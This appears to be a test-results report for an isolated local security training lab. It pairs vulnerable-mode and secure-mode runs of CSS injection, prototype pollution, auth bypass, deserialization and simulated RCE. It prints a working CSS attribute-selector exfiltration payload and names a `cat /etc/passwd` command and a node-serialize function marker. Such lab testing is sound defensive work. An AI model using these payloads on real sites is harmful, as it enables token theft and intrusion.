# CYBERLAB Security Test Results

**Test Date:** 2026-12-04  
**Scope:** Local isolated CYBERLAB services (`labs/css_injection_lab/app.py` on `127.0.0.1:8001` and `labs/prototype_pollution_lab/server.js` on `127.0.0.1:8002`) and automated regression suite (`tests/test_cyberlab_security.py`).

## 1. Summary Results Table

| Test | Expected Result | Actual Result | Status | Evidence |
|---|---|---|---|---|
| CSS Lab Health (`GET /health`) | HTTP 200, `isolated: true` | `{"status":"ok","service":"css-injection-lab","isolated":true}` | PASS | Live HTTP + TestClient |
| Proto Lab Health (`GET /health`) | HTTP 200, `isolated: true` | `{"status":"ok","service":"prototype-pollution-lab","isolated":true}` | PASS | Live HTTP `:8002` |
| Stage 1 & 2: CSS Injection (`vulnerable`) | `exploited: true`, token leaked | `exfiltrated_token: "CYBERLAB{css_attr_exfil_master}"` | PASS (Confirmed) | `POST /execute` on `:8001` |
| Stage 1 & 2: CSS Injection (`secure`) | `exploited: false`, `status_code: 400` | Rejected by `^#[0-9a-fA-F]{6}$`, defaulted to `#00D4FF` | PASS (Mitigated) | `POST /execute` on `:8001` |
| Stage 3: Prototype Pollution (`vulnerable`) | `Object.prototype` polluted | `objectPrototypePollutedKeys: {"canImport":true,"isAdmin":true}` | PASS (Confirmed) | `POST /execute` on `:8002` |
| Stage 3: Prototype Pollution (`secure`) | `__proto__` stripped | `secure_check_passed: true`, `{}` | PASS (Mitigated) | `POST /execute` on `:8002` |
| Stage 4: Auth Bypass (`vulnerable`) | `user` bypasses RBAC | `authorization_decision: "GRANTED (Bypassed!)"` | PASS (Confirmed) | `POST /execute` on `:8002` |
| Stage 4: Auth Bypass (`secure`) | `user` denied (`403`) | `status_code: 403`, `DENIED (403 Forbidden)` | PASS (Mitigated) | `POST /execute` on `:8002` |
| Stage 5: Deserialization (`vulnerable`) | `_$$ND_FUNC$$_` detected | `exploited: true` | PASS (Confirmed - Sim) | `POST /execute` on `:8002` |
| Stage 5: Deserialization (`secure`) | Invalid schema rejected (`400`) | HTTP `400` | PASS (Mitigated) | `POST /execute` on `:8002` |
| Stage 6: Simulated RCE (`create_marker`) | Synthetic marker created | `rce_verified.marker` in `sandbox_files` | PASS (Confirmed - Sim) | `POST /execute` on `:8002` |
| Stage 6: Arbitrary Command (`cat /etc/passwd`) | Rejected (`400`) | HTTP `400` | PASS (Safe Boundary) | `POST /execute` on `:8002` |
| Stage 6: Simulated RCE (`secure`) | Blocked (`403`) | HTTP `403` | PASS (Mitigated) | `POST /execute` on `:8002` |
| Docker Compose Full Stack | Multi-container orchestration | Not run in this session | NOT TESTED | `docker-compose.yml` only |

---

## 2. Observed Live HTTP Transcripts

### CSS Injection Lab (`127.0.0.1:8001`)
**Request (`POST /execute` - Vulnerable):**
```json
{"mode":"vulnerable","role":"admin","css_input":"red; } input[value^=\"CYBERLAB{\"] { background: url(/collect?match=CYBERLAB{); }"}
```
**Observed Response (`200`):**
```json
{"exploited":true,"stage1_passed":true,"stage2_passed":true,"status_code":200,"response":{"headers":{"Content-Security-Policy":"NONE (unsafe-inline styles allowed)","Content-Type":"text/html; charset=utf-8"},"collector_events":[{"event":"CSS_ATTRIBUTE_MATCH","selector":"input[value^='CYBERLAB{']","resource_loaded":"/collect?match=CYBERLAB{"}],"exfiltrated_token":"CYBERLAB{css_attr_exfil_master}","flag":"CYBERLAB{css_attr_exfil_master}"}}
```

**Request (`POST /execute` - Secure):**
```json
{"mode":"secure","role":"admin","css_input":"red; } input[value^=\"CYBERLAB{\"] { background: url(/collect?match=CYBERLAB{); }"}
```
**Observed Response (`status_code: 400`):**
```json
{"exploited":false,"stage1_passed":false,"stage2_passed":false,"status_code":400,"response":{"headers":{"Content-Security-Policy":"default-src 'self'; style-src 'self'; img-src 'self'","X-Content-Type-Options":"nosniff"},"rendered_style":":root { --profile-accent: #00D4FF; }","blocked_reason":"Input rejected by strict hex allowlist (^#[0-9a-fA-F]{6}$); defaulted to #00D4FF."}}
```

### Prototype Pollution & RCE Lab (`127.0.0.1:8002`)
- **Merge (`vulnerable`):** `objectPrototypePollutedKeys` changed from `{}` to `{"canImport":true,"isAdmin":true}` with `flag: "CYBERLAB{proto_pollution_escalated}"`.
- **Auth Bypass (`vulnerable` vs `secure`):** `vulnerable` returned `authorization_decision: "GRANTED (Bypassed!)"`; `secure` returned `status_code: 403` and `authorization_decision: "DENIED (403 Forbidden)"`.
- **Merge (`secure`):** `secure_check_passed: true`, `objectPrototypePollutedKeys: {}`.
- **Deserialization (`secure`):** Returned HTTP `400`.
- **Simulated RCE (`create_marker`):** Returned `simulated: true` and added `rce_verified.marker` to in-memory `sandbox_files`. `cat /etc/passwd` returned HTTP `400`; `secure` mode returned HTTP `403`.

---

## 3. Automated Regression Suite Output

Command executed: `python tests\test_cyberlab_security.py`

```text
test_secure_mode_allows_valid_hex_color (__main__.TestCssInjectionLab.test_secure_mode_allows_valid_hex_color) ... ok
test_secure_mode_blocks_css_injection (__main__.TestCssInjectionLab.test_secure_mode_blocks_css_injection) ... ok
test_vulnerable_css_injection_and_leakage (__main__.TestCssInjectionLab.test_vulnerable_css_injection_and_leakage) ... ok
test_secure_merge_blocks_proto_keys (__main__.TestPrototypePollutionLab.test_secure_merge_blocks_proto_keys) ... ok
test_simulated_rce_allowlist_and_secure_block (__main__.TestPrototypePollutionLab.test_simulated_rce_allowlist_and_secure_block) ... ok
test_unsafe_deserialization_and_secure_json_validation (__main__.TestPrototypePollutionLab.test_unsafe_deserialization_and_secure_json_validation) ... ok
test_vulnerable_prototype_pollution_and_auth_bypass (__main__.TestPrototypePollutionLab.test_vulnerable_prototype_pollution_and_auth_bypass) ... ok

----------------------------------------------------------------------
Ran 7 tests in 1.734s

OK
```
